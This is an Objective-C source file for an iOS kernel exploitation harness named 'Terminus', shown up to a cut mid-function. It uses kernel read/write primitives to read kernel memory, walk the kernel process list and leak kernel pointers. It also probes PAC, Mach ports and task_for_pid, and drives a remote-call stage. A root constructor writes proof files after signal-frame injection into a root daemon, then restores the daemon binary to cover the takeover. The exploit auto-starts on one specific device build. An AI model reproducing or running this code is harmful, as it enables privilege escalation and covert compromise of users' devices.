#import "krw.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import <mach/mach.h>
#import <mach/task_info.h>

#import <UIKit/UIKit.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <netinet/in.h>
#import <sys/socket.h>
#import <spawn.h>
#import <sys/wait.h>
#import <signal.h>
#import <pthread.h>
#import <sys/ucontext.h>
#import <dlfcn.h>
#import <sys/stat.h>
#import <crt_externs.h>
#import <notify.h>

// v178 : capture des 29 registres du cadre de signal, sans rien restaurer.
static volatile uint64_t v178Regs[29];
static volatile uint64_t v178SP, v178PC, v178MCtx, v178Neon;
static volatile int v178Hits;

static void v178SignalHandler(int signo, siginfo_t *info, void *ctx)
{
    ucontext_t *uc = (ucontext_t *)ctx;
    v178Hits++;
    uint64_t *ss = (uint64_t *)&uc->uc_mcontext->__ss;
    for (int i = 0; i < 29; i++) v178Regs[i] = ss[i];
    v178SP = ss[31];
    v178PC = ss[32];
    v178MCtx = (uint64_t)(uintptr_t)uc->uc_mcontext;
    v178Neon = (uint64_t)(uintptr_t)&uc->uc_mcontext->__ns;
}

// v177 : capture des registres du cadre de signal, et restauration.
static volatile uint64_t v177Regs[29];
static volatile uint64_t v177SP, v177PC;
static volatile uint64_t v177Orig[5];
static volatile int v177Slots[5];
static volatile int v177Hits;

static void v177SignalHandler(int signo, siginfo_t *info, void *ctx)
{
    ucontext_t *uc = (ucontext_t *)ctx;
    v177Hits++;
    uint64_t *ss = (uint64_t *)&uc->uc_mcontext->__ss;
    for (int i = 0; i < 29; i++) v177Regs[i] = ss[i];
    v177SP = ss[31];
    v177PC = ss[32];
    // on rend au thread ses registres d'origine avant de sortir, sinon il
    // reprendrait avec nos marqueurs.
    for (int k = 0; k < 5; k++) ss[v177Slots[k]] = v177Orig[k];
}

// v174 : capture du cadre de signal construit par le noyau.
static volatile uint64_t v174SP, v174PC, v174MCtx, v174Neon;
static volatile int v174Hits;
static volatile int v174KillRc = -1;
static pthread_t v174Target;

static void v174SignalHandler(int signo, siginfo_t *info, void *ctx)
{
    ucontext_t *uc = (ucontext_t *)ctx;
    v174Hits++;
    // __darwin_arm_thread_state64 : x[29] a 0x00, fp 0xe8, lr 0xf0,
    // sp 0xf8, pc 0x100.  On lit par offset : les noms de champs varient
    // d'un SDK a l'autre, les offsets non.
    v174SP = ((uint64_t *)&uc->uc_mcontext->__ss)[31];
    v174PC = ((uint64_t *)&uc->uc_mcontext->__ss)[32];
    v174MCtx = (uint64_t)(uintptr_t)uc->uc_mcontext;
    v174Neon = (uint64_t)(uintptr_t)&uc->uc_mcontext->__ns;
}

static void *v174HelperThread(void *arg)
{
    usleep(300000);
    v174KillRc = pthread_kill(v174Target, SIGUSR2);
    return NULL;
}

static void v167NoopSignalHandler(int signo) { (void)signo; }

// v130: proc_listallpids / proc_name sont declares ici plutot qu'importes.
// `#import <libproc.h>` fait echouer ScanDependencies de main.m sur ce SDK
// (build v130 en echec), alors que les symboles sont bien dans libSystem.
extern int proc_listallpids(void *buffer, int buffersize);
extern int proc_name(int pid, void *buffer, uint32_t buffersize);

// v182 : preuve d'execution en root.  Si le binaire est charge par un daemon
// root (injection signal-frame), ce constructeur s'execute avant main en uid 0,
// ecrit la preuve, puis sort.  En lancement normal (uid 501) il ne fait rien.
// v184 : preuve d'execution en root, puis AUTO-RESTAURATION du binaire
// d'origine.  Si le binaire est charge par un daemon root (injection
// signal-frame), ce constructeur s'execute avant main en uid 0, ecrit la preuve,
// puis re-execute le binaire d'origine passe en argv[1] : le processus redevient
// alors le daemon, meme pid, meme uid.  En lancement normal (uid 501) il ne
// fait rien.
// v186 : preuve d'execution en root, puis AUTO-RESTAURATION du binaire
// d'origine.  argv[1] = nom du binaire a restaurer, argv[2] = repertoire ou
// ecrire la preuve lisible depuis notre app.
static void TerminusWriteRootExecProof(const char *path, const char *arg0)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return;
    char line[512];
    int length = snprintf(line, sizeof(line),
        "uid=%u euid=%u getuid=%u geteuid=%u pid=%d argv0=%s\n",
        (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getuid(),
        (unsigned)geteuid(), (int)getpid(), arg0 ? arg0 : "?");
    if (length > 0 && (size_t)length < sizeof(line)) {
        ssize_t ignored = write(fd, line, (size_t)length);
        (void)ignored;
    }
    fsync(fd);
    close(fd);
    chown(path, 0, 0);
    chmod(path, 0644);
}

__attribute__((constructor))
static void TerminusRootExecProofConstructor(void)
{
    if (getuid() != 0 || geteuid() != 0) return;

    char **argv = _NSGetArgv();
    char *arg0 = (argv && argv[0]) ? argv[0] : NULL;
    char *restoreName = (argv && argv[1]) ? argv[1] : NULL;
    char *docDir = (argv && argv[2]) ? argv[2] : NULL;

    if (arg0) {
        const char *slash = strrchr(arg0, '/');
        if (slash) {
            size_t dirLength = (size_t)(slash - arg0);
            const char *suffixes[] = {"/Documents/r", "/tmp/r"};
            for (int i = 0; i < 2; i++) {
                size_t suffixLength = strlen(suffixes[i]);
                char container[1024];
                if (dirLength + suffixLength < sizeof(container)) {
                    memcpy(container, arg0, dirLength);
                    memcpy(container + dirLength, suffixes[i], suffixLength);
                    container[dirLength + suffixLength] = '\0';
                    TerminusWriteRootExecProof(container, arg0);
                }
            }
        }
    }
    TerminusWriteRootExecProof("/private/var/tmp/terminus_root_proof", arg0);

    // la preuve lisible depuis notre app : <argv[2]>/r
    if (docDir && docDir[0]) {
        char docPath[1024];
        snprintf(docPath, sizeof(docPath), "%s/r", docDir);
        TerminusWriteRootExecProof(docPath, arg0);
    }

    usleep(200000);

    // Auto-restauration : on rend le processus au daemon d'origine.
    if (restoreName && restoreName[0]) {
        char restorePath[256];
        snprintf(restorePath, sizeof(restorePath), "/usr/libexec/%s",
                 restoreName);
        char *newArgv[2] = {restorePath, NULL};
        execve(restorePath, newArgv, NULL);
        TerminusWriteRootExecProof("/private/var/tmp/terminus_restore_failed",
                                   restorePath);
        if (docDir && docDir[0]) {
            char failPath[1024];
            snprintf(failPath, sizeof(failPath), "%s/restore_failed", docDir);
            TerminusWriteRootExecProof(failPath, restorePath);
        }
    }
    _exit(0);
}

static NSString *SystemValue(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) {
        return @"?";
    }

    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

@interface TerminusViewController : UIViewController
@property(nonatomic) UITextView *output;
@property(nonatomic) UIButton *runButton;
@property(nonatomic) NSMutableArray<NSString *> *pendingLogs;
@property(nonatomic) BOOL logFlushPending;
@property(nonatomic) BOOL running;
@property(nonatomic) BOOL autoStarted;
@property(nonatomic) BOOL suppressRunLog;
@end

@implementation TerminusViewController

- (NSString *)headerText
{
    return [NSString stringWithFormat:
        @"Terminus\n%@ / %@\n\nTap RUN TESTS to initialize and verify kernel I/O.\n",
        SystemValue("hw.machine"), SystemValue("kern.osversion")];
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;

    self.output = [UITextView new];
    self.output.translatesAutoresizingMaskIntoConstraints = NO;
    self.output.backgroundColor = UIColor.blackColor;
    self.output.textColor = UIColor.whiteColor;
    self.output.font = [UIFont monospacedSystemFontOfSize:12
                                                   weight:UIFontWeightRegular];
    self.output.editable = NO;
    self.output.alwaysBounceVertical = YES;
    self.output.text = self.headerText;
    self.pendingLogs = [NSMutableArray array];
    [self loadPreviousRunLog];

    self.runButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.runButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.runButton.backgroundColor = UIColor.whiteColor;
    self.runButton.tintColor = UIColor.blackColor;
    self.runButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    [self.runButton addTarget:self action:@selector(run)
             forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:self.output];
    [self.view addSubview:self.runButton];
    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [self.output.topAnchor constraintEqualToAnchor:safe.topAnchor],
        [self.output.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor
                                                  constant:12],
        [self.output.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor
                                                   constant:-12],
        [self.output.bottomAnchor constraintEqualToAnchor:self.runButton.topAnchor],
        [self.runButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.runButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.runButton.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor
                                                    constant:-10],
        [self.runButton.heightAnchor constraintEqualToConstant:44],
    ]];
}

- (void)viewDidAppear:(BOOL)animated
{
    [super viewDidAppear:animated];
    if (self.autoStarted) return;
    BOOL autoFlag = [NSProcessInfo.processInfo.arguments containsObject:@"--auto"];
    NSString *machine = [SystemValue("hw.machine") lowercaseString];
    NSString *build = SystemValue("kern.osversion");
    BOOL isTargetDevice = [machine isEqualToString:@"iphone17,2"] &&
                          [build isEqualToString:@"24A446"];
    if (!autoFlag && !isTargetDevice) return;
    self.autoStarted = YES;
    [self run];
}


- (NSString *)runLogPath
{
    NSArray<NSString *> *directories = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    if (!directories.count) return nil;
    return [directories.firstObject stringByAppendingPathComponent:@"terminus_run.log"];
}

- (void)writeRunLog:(NSString *)line
{
    if (self.suppressRunLog || !line.length) return;
    NSString *path = [self runLogPath];
    if (!path.length) return;
    NSFileManager *manager = [NSFileManager defaultManager];
    if (![manager fileExistsAtPath:path]) {
        [manager createFileAtPath:path contents:[NSData data] attributes:nil];
    }
    NSFileHandle *handle = [NSFileHandle fileHandleForWritingAtPath:path];
    if (!handle) return;
    @try {
        [handle seekToEndOfFile];
        NSString *payload = [line stringByAppendingString:@"\n"];
        [handle writeData:[payload dataUsingEncoding:NSUTF8StringEncoding]];
        [handle synchronizeFile];
    } @catch (NSException *exception) {
        // le journal fichier est best effort : ne jamais interrompre la sonde
    }
    [handle closeFile];
}

- (void)loadPreviousRunLog
{
    NSString *path = [self runLogPath];
    if (!path.length) return;
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data.length) return;
    NSString *text = [[NSString alloc] initWithData:data
                                           encoding:NSUTF8StringEncoding];
    self.suppressRunLog = YES;
    if (text.length) {
        [self appendNow:@"===== PREVIOUS RUN (journal fichier) ====="];
        [self appendNow:text];
    }
    self.suppressRunLog = NO;
    // v78: archive previous log before truncating (panic logs were lost)
    NSString *archive = [[path stringByDeletingPathExtension]
        stringByAppendingFormat:@"_prev.%@", path.pathExtension ?: @"txt"];
    [[NSFileManager defaultManager] removeItemAtPath:archive error:nil];
    [[NSFileManager defaultManager] copyItemAtPath:path toPath:archive error:nil];
    [[NSFileManager defaultManager] createFileAtPath:path
                                            contents:[NSData data]
                                          attributes:nil];
}
- (void)appendNow:(NSString *)line
{
    [self writeRunLog:line];
    self.output.text = [self.output.text stringByAppendingFormat:@"%@\n", line];
    [self.output scrollRangeToVisible:NSMakeRange(self.output.text.length, 0)];
}

- (void)flushLogs
{
    if (!self.pendingLogs.count) return;
    [self appendNow:[self.pendingLogs componentsJoinedByString:@"\n"]];
    [self.pendingLogs removeAllObjects];
}

- (void)append:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:line];
    });
}

- (void)appendLog:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.pendingLogs addObject:line];
        if (self.logFlushPending) return;
        self.logFlushPending = YES;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 250 * NSEC_PER_MSEC),
                       dispatch_get_main_queue(), ^{
            self.logFlushPending = NO;
            [self flushLogs];
        });
    });
}

- (void)appendStage:(NSString *)title
{
    [self append:[NSString stringWithFormat:@"\n== %@ ==", title]];
}

- (void)setRunTitle:(NSString *)title
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.runButton setTitle:title forState:UIControlStateNormal];
    });
}

- (void)finish:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        self.running = NO;
        self.runButton.enabled = status != KRWStatusOK;
        [self.runButton setTitle:status == KRWStatusOK ? @"PASS" : @"TRY AGAIN"
                         forState:UIControlStateNormal];
    });
}

static NSString *HexBytes(const void *bytes, size_t length) {
    const uint8_t *values = (const uint8_t *)bytes;
    NSMutableString *text =
        [NSMutableString stringWithCapacity:length * 2];
    for (size_t index = 0; index < length; ++index) {
        [text appendFormat:@"%02x", values[index]];
    }
    return text;
}

- (int)runBulkAPIProof
{
    // Everything below goes through the public API only: the duo
    // harness consumes krw_kreadbuf() with an open bulk session.
    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"bulk session begin failed: %@", krw_last_error()]];
        return status;
    }
    [self append:@"KRW_API bulk session opened through the public API."];

    KRWInfo info = krw_info();
    uint8_t first[16] = {0};
    uint8_t second[16] = {0};
    status = krw_kreadbuf(info.kernelBase, first, sizeof(first));
    if (status == KRWStatusOK) {
        status = krw_kreadbuf(info.kernelBase + sizeof(first),
                             second, sizeof(second));
    }
    uint32_t magic = 0;
    memcpy(&magic, first, sizeof(magic));
    BOOL magicOK = magic == UINT32_C(0xfeedfacf);
    [self append:[NSString stringWithFormat:
        @"KRW_API kreadbuf kernel_base=%#llx bytes=%@",
        info.kernelBase, HexBytes(first, sizeof(first))]];
    [self append:[NSString stringWithFormat:
        @"KRW_API kreadbuf kernel_base+16 bytes=%@",
        HexBytes(second, sizeof(second))]];

    int endStatus = krw_kread_bulk_session_end();
    if (endStatus != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"bulk session end failed: %@", krw_last_error()]];
        return endStatus;
    }
    [self append:@"KRW_API bulk session closed."];
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:@"kreadbuf failed: %@",
            krw_last_error()]];
        return status;
    }
    if (!magicOK) {
        [self append:[NSString stringWithFormat:
            @"kernel magic mismatch: 0x%08x", magic]];
        return KRWStatusVerificationFailed;
    }
    [self append:@"KRW_API bulk public read PASS magic=0xfeedfacf"];
    return KRWStatusOK;
}

static BOOL RCReadKernelBytes(uint64_t address, void *output,
                              size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static BOOL RCPrintableName(NSString *name) {
    if (!name.length || name.length > 20) return NO;
    for (NSUInteger index = 0; index < name.length; ++index) {
        unichar c = [name characterAtIndex:index];
        if (c < 0x20 || c > 0x7e) return NO;
    }
    return YES;
}

static NSString *RCProcName(uint64_t proc) {
    char name[17] = {0};
    if (!RCReadKernelBytes(proc + 0x56d, name, sizeof(name) - 1)) {
        return @"?";
    }
    return [NSString stringWithUTF8String:name] ?: @"?";
}

// The raw list head is a tagged pointer: decode it the way THIS build encodes
// pointers (39-bit VA, SMR tag in the low bits) and keep the reading that
// yields a real process name and PID.
//
// v127: the previous version also tried three SYNTHESISED forms of the head
// pointer, one of which -- (raw & 0x0000ffffffffffff) -- is not a canonical
// address at all.  Reading candidate+0x60 there faults the kernel and reboots
// the device: that is exactly how v109 died ("lecture a T + 161875*16 ou T etait
// une tete de liste").  Only decoded, canonical candidates are read now.
static uint64_t RCResolveProcHead(uint64_t raw, uint32_t *pidOut,
                                NSString **nameOut) {
    const uint64_t kVA39 = 0x7fffffffffULL;
    const uint64_t kSign39 = 0x4000000000ULL;
    const uint64_t rawLow = raw & kVA39;
    const uint64_t forms[2] = {
        rawLow,
        rawLow & ~UINT64_C(0x1F),
    };
    for (NSUInteger index = 0; index < 2; ++index) {
        uint64_t candidate = forms[index];
        if (candidate & kSign39) candidate |= ~kVA39;
        if (!candidate) continue;
        // garde : adresse canonique du noyau (bits 63..42 a 1) ou rien n'est lu
        if ((candidate & 0xfffffc0000000000ULL) != 0xfffffc0000000000ULL) {
            continue;
        }
        uint32_t pid = 0;
        if (!RCReadKernelBytes(candidate + 0x60, &pid, sizeof(pid))) {
            continue;
        }
        if (pid == 0 || pid > 100000) continue;
        NSString *name = RCProcName(candidate);
        if (!RCPrintableName(name)) continue;
        if (pidOut) *pidOut = pid;
        if (nameOut) *nameOut = name;
        return candidate;
    }
    return 0;
}

- (int)runProcListProbe
{
    NSString *raw = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_ALLPROC_CANDIDATES"];
    if (!raw.length) {
        // The duo's values for both supported builds, shifted by the VM
        // difference this kernel uses (0xfffffff0... here against
        // 0xfffffe00... in the duo table), plus the unshifted values.
        raw = @"0xfffffff00b7c8840,0xfffffff00b7cc840,"
              @"0xfffffe000b7c8840,0xfffffe000b7cc840";
    }
    NSArray<NSString *> *parts =
        [raw componentsSeparatedByString:@","];
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;

    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"bulk session begin failed: %@", krw_last_error()]];
        return status;
    }

    for (NSString *part in parts) {
        NSString *trimmed = [part stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!trimmed.length) continue;
        uint64_t candidate = strtoull(trimmed.UTF8String, NULL, 0);
        uint64_t address = candidate + slide;
        uint64_t head = 0;
        if (!RCReadKernelBytes(address, &head, sizeof(head))) {
            [self append:[NSString stringWithFormat:
                @"candidate %@ read failed: %@", trimmed,
                krw_last_error()]];
            continue;
        }
        uint32_t headPID = 0;
        NSString *headName = nil;
        uint64_t proc = RCResolveProcHead(head, &headPID, &headName);
        [self append:[NSString stringWithFormat:
            @"candidate %@ runtime=%#llx head=%#llx resolved=%#llx "
            @"name=%@ pid=%u", trimmed, address, head, proc, headName,
            headPID]];
        if (!proc) continue;
        unsigned printed = 0;
        for (unsigned index = 0; index < 64; ++index) {
            uint32_t pid = 0;
            uint64_t next = 0;
            if (!RCReadKernelBytes(proc + 0x60, &pid, sizeof(pid)) ||
                !RCReadKernelBytes(proc, &next, sizeof(next))) {
                break;
            }
            [self append:[NSString stringWithFormat:
                @"  proc[%u] name=%@ pid=%u next=%#llx", index,
                RCProcName(proc), pid, next]];
            ++printed;
            uint64_t following = 0;
            const uint64_t forms[4] = {
                next,
                (next & 0x0000ffffffffffffULL) | 0xffff000000000000ULL,
                (next & 0x0000ffffffffffffULL) | 0xffff800000000000ULL,
                next & 0x0000ffffffffffffULL,
            };
            for (NSUInteger form = 0; form < 4; ++form) {
                uint64_t normalized = forms[form] | 0x0f00000000000000ULL;
                if (!forms[form] ||
                    (normalized & 0xffff800000000000ULL) !=
                        0xffff800000000000ULL) {
                    continue;
                }
                uint32_t testPID = 0;
                NSString *testName = nil;
                if (RCResolveProcHead(forms[form], &testPID, &testName)) {
                    following = forms[form];
                    break;
                }
            }
            if (!following || following == proc) break;
            proc = following;
        }
        [self append:[NSString stringWithFormat:
            @"  candidate %@ walked %u entries", trimmed, printed]];
    }

    int endStatus = krw_kread_bulk_session_end();
    if (endStatus != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"bulk session end failed: %@", krw_last_error()]];
        return endStatus;
    }
    return KRWStatusOK;
}

- (int)runDuoRemotecall
{
    if (!krw_duo_remotecall_milestone_is_supported()) {
        [self append:@"duo harness reports no support for this "
                         @"machine/build"];
        return KRWStatusNotReady;
    }
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    if (!RCDuoWorkerIOConnect(&io, NULL, &error)) {
        [self append:[NSString stringWithFormat:
            @"worker connect failed: %@",
            error.localizedDescription ?: @"unknown"]];
        return KRWStatusPrimitiveFailed;
    }
    if (!krw_duo_attach_worker_io(&io, &error)) {
        [self append:[NSString stringWithFormat:
            @"worker attach failed: %@",
            error.localizedDescription ?: @"unknown"]];
        RCDuoWorkerIOClose(&io);
        return KRWStatusPrimitiveFailed;
    }
    BOOL passed = krw_duo_remote_call(^(NSInteger stage) {
        [self append:[NSString stringWithFormat:@"duo stage %ld",
            (long)stage]];
    }, ^(NSString *line) {
        [self append:line];
    }, &error);
    krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        [self append:[NSString stringWithFormat:
            @"duo remote call failed: %@",
            error.localizedDescription ?: @"unknown"]];
        return KRWStatusVerificationFailed;
    }
    return KRWStatusOK;
}

- (int)runDuoStage:(NSInteger)stage
{
    NSError *error = nil;
    krw_log_block_t logger = ^(NSString *line) {
        [self append:line];
    };
    if (stage == 1) {
        uint64_t signedValue = 0;
        if (!krw_duo_pac_self_test(&signedValue, &error)) {
            [self append:[NSString stringWithFormat:
                @"duo stage 1 PAC self test failed: %@",
                error.localizedDescription ?: @"unknown"]];
            return KRWStatusVerificationFailed;
        }
        [self append:[NSString stringWithFormat:
            @"duo stage 1 PAC self test PASS signed=%#llx",
            signedValue]];
        return KRWStatusOK;
    }
    if (stage == 2) {
        if (!krw_duo_port_probe(logger, &error)) {
            [self append:[NSString stringWithFormat:
                @"duo stage 2 port probe failed: %@",
                error.localizedDescription ?: @"unknown"]];
            return KRWStatusVerificationFailed;
        }
        [self append:@"duo stage 2 port probe PASS"];
        return KRWStatusOK;
    }
    if (stage == 3) {
        if (!krw_duo_ipc_pac_compare(logger, &error)) {
            [self append:[NSString stringWithFormat:
                @"duo stage 3 IPC PAC compare failed: %@",
                error.localizedDescription ?: @"unknown"]];
            return KRWStatusVerificationFailed;
        }
        [self append:@"duo stage 3 IPC PAC compare PASS"];
        return KRWStatusOK;
    }
    if (stage == 4) {
        mach_port_t taskPort = MACH_PORT_NULL;
        if (!krw_duo_task_for_pid_policy_probe(&taskPort, logger, &error)) {
            [self append:[NSString stringWithFormat:
                @"duo stage 4 task_for_pid policy probe failed: %@",
                error.localizedDescription ?: @"unknown"]];
            return KRWStatusVerificationFailed;
        }
        [self append:[NSString stringWithFormat:
            @"duo stage 4 task_for_pid policy probe PASS port=%u",
            taskPort]];
        if (taskPort != MACH_PORT_NULL) {
            mach_port_deallocate(mach_task_self(), taskPort);
        }
        return KRWStatusOK;
    }
    if (stage == 6) {
        // v161 : sonde en LECTURE SEULE du pont de port kmsg.  Elle lit le
        // descripteur de port d'un message Mach que nous avons mis en file, et
        // le port de tache cache de SpringBoard a task+0xc0 (mesure v161 :
        // io_bits=0x211, type 17, exactement ce qu'exige le moteur duo).  Aucun
        // etat noyau n'est modifie.
        if (!krw_duo_kmsg_port_bridge_probe(logger, &error)) {
            [self append:[NSString stringWithFormat:
                @"duo stage 6 kmsg port bridge probe failed: %@",
                error.localizedDescription ?: @"unknown"]];
            return KRWStatusVerificationFailed;
        }
        [self append:@"duo stage 6 kmsg port bridge probe PASS"];
        return KRWStatusOK;
    }
    return [self runDuoRemotecall];
}


- (int)runProcLeakProbe
{
    pid_t pid = getpid();
    [self append:[NSString stringWithFormat:
        @"LEAK probe pid=%d ppid=%d uid=%d", pid, getppid(), getuid()]];

    // --- sysctl(KERN_PROC_PID) : notre propre entree --------------------
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, (int)pid };
    size_t size = 0;
    int rc = sysctl(mib, 4, NULL, &size, NULL, 0);
    [self append:[NSString stringWithFormat:
        @"LEAK sysctl(KERN_PROC_PID) query rc=%d size=%zu", rc, size]];
    if (rc == 0 && size > 0 && size < (1u << 20)) {
        uint8_t *buffer = calloc(1, size);
        size_t got = size;
        rc = sysctl(mib, 4, buffer, &got, NULL, 0);
        [self append:[NSString stringWithFormat:
            @"LEAK sysctl(KERN_PROC_PID) fetch rc=%d got=%zu", rc, got]];
        if (rc == 0 && got > 0) {
            for (size_t off = 0; off < got && off < 320; off += 16) {
                NSMutableString *row = [NSMutableString string];
                for (size_t k = 0; k < 16 && off + k < got; ++k) {
                    [row appendFormat:@"%02x", buffer[off + k]];
                }
                [self append:[NSString stringWithFormat:@"LEAK pid0 +%03zx %@",
                             off, row]];
            }
            for (size_t off = 0; off + 8 <= got; off += 8) {
                uint64_t value = 0;
                memcpy(&value, buffer + off, 8);
                if (value && (value >> 40) == 0xffff) {
                    [self append:[NSString stringWithFormat:
                        @"LEAK pid0 kptr +%03zx = %#llx", off, value]];
                }
            }
        }
        free(buffer);
    }

    // --- sysctl(KERN_PROC_ALL) : toutes les entrees ----------------------
    int mibAll[3] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t allSize = 0;
    rc = sysctl(mibAll, 3, NULL, &allSize, NULL, 0);
    [self append:[NSString stringWithFormat:
        @"LEAK sysctl(KERN_PROC_ALL) query rc=%d size=%zu", rc, allSize]];
    if (rc == 0 && allSize > 0 && allSize < (16u << 20)) {
        uint8_t *all = calloc(1, allSize);
        size_t got = allSize;
        rc = sysctl(mibAll, 3, all, &got, NULL, 0);
        [self append:[NSString stringWithFormat:
            @"LEAK sysctl(KERN_PROC_ALL) fetch rc=%d got=%zu", rc, got]];
        if (rc == 0 && got > 0) {
            unsigned hits = 0;
            for (size_t off = 0; off + 8 <= got; off += 8) {
                uint64_t value = 0;
                memcpy(&value, all + off, 8);
                if (value && (value >> 40) == 0xffff) {
                    if (hits < 200) {
                        [self append:[NSString stringWithFormat:
                            @"LEAK all kptr +%06zx = %#llx", off, value]];
                    }
                    ++hits;
                }
            }
            [self append:[NSString stringWithFormat:
                @"LEAK all kernel pointers=%u total=%zu", hits, got]];
        }
        free(all);
    }

    // --- task_for_pid : la voie courte vers root -------------------------
    NSMutableArray<NSNumber *> *pids = [NSMutableArray array];
    [pids addObject:@(pid)];
    [pids addObject:@(getppid())];
    [pids addObject:@(1)];
    NSString *extra = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TFP_PIDS"];
    for (NSString *part in [extra componentsSeparatedByString:@","]) {
        int value = atoi(part.UTF8String);
        if (value > 0) [pids addObject:@(value)];
    }
    for (NSNumber *number in pids) {
        mach_port_t taskPort = MACH_PORT_NULL;
        kern_return_t kr = task_for_pid(mach_task_self(), number.intValue,
                                        &taskPort);
        [self append:[NSString stringWithFormat:
            @"LEAK task_for_pid(%d) kr=%d port=0x%x",
            number.intValue, kr, taskPort]];
        if (kr == KERN_SUCCESS) {
            struct task_basic_info_64 info;
            mach_msg_type_number_t count = TASK_BASIC_INFO_64_COUNT;
            kern_return_t infoKr = task_info(taskPort, TASK_BASIC_INFO_64,
                                             (task_info_t)&info, &count);
            [self append:[NSString stringWithFormat:
                @"LEAK task_info(%d) kr=%d suspend=%d virtual=%llu resident=%llu",
                number.intValue, infoKr, info.suspend_count,
                info.virtual_size, info.resident_size]];
            mach_port_deallocate(mach_task_self(), taskPort);
        }
    }

    [self append:[NSString stringWithFormat:
        @"LEAK task_self_port=0x%x thread_self_port=0x%x",
        mach_task_self(), mach_thread_self()]];
    return KRWStatusOK;
}


static uint64_t RCCanonicalKernelPointer(uint64_t raw) {
    // Le noyau de cet appareil vit dans 0xfffffff0_xxxxxxxx : on retire les
    // bits de signature (PAC) du haut et on restaure les bits hauts.
    return (raw & 0x0000ffffffffffffULL) | 0xffff000000000000ULL;
}

static BOOL RCIsCanonicalKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & 0x20000000000ULL) != 0;
}

- (int)runHashProbe
{
    NSString *raw = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_GLOBAL_CANDIDATES"];
    if (!raw.length) {
        [self append:@"HASH probe: KRW_GLOBAL_CANDIDATES is empty"];
        return KRWStatusInvalidArgument;
    }
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;

    NSString *pidText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_PID"];
    uint32_t wanted = pidText.length ? (uint32_t)atoi(pidText.UTF8String)
                                      : (uint32_t)getpid();

    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"HASH bulk session begin failed: %@", krw_last_error()]];
        return status;
    }
    uint64_t kernelMagic = 0;
    int magicStatus = krw_kreadbuf(info.kernelBase, &kernelMagic,
                                   sizeof(kernelMagic));
    [self append:[NSString stringWithFormat:
        @"HASH guard kernel_base=%@ magic=0x%08x status=%d slide=0x%llx",
        [NSString stringWithFormat:@"%#llx", info.kernelBase],
        (uint32_t)(kernelMagic & 0xffffffffULL), magicStatus, slide]];
    if (magicStatus != KRWStatusOK ||
        (kernelMagic & 0xffffffffULL) != 0xfeedfacfULL) {
        [self append:@"HASH probe aborted: kernel base magic invalid"];
        return KRWStatusVerificationFailed;
    }

    // Surcharge de mesure : table et shift connus -> descripteur fabrique.
    NSString *tableText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_TABLE_STATIC"];
    NSString *shiftText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_SHIFT"];
    if (tableText.length && shiftText.length) {
        uint64_t tableStatic = strtoull(tableText.UTF8String, NULL, 0);
        uint64_t tableRuntime = tableStatic + slide;
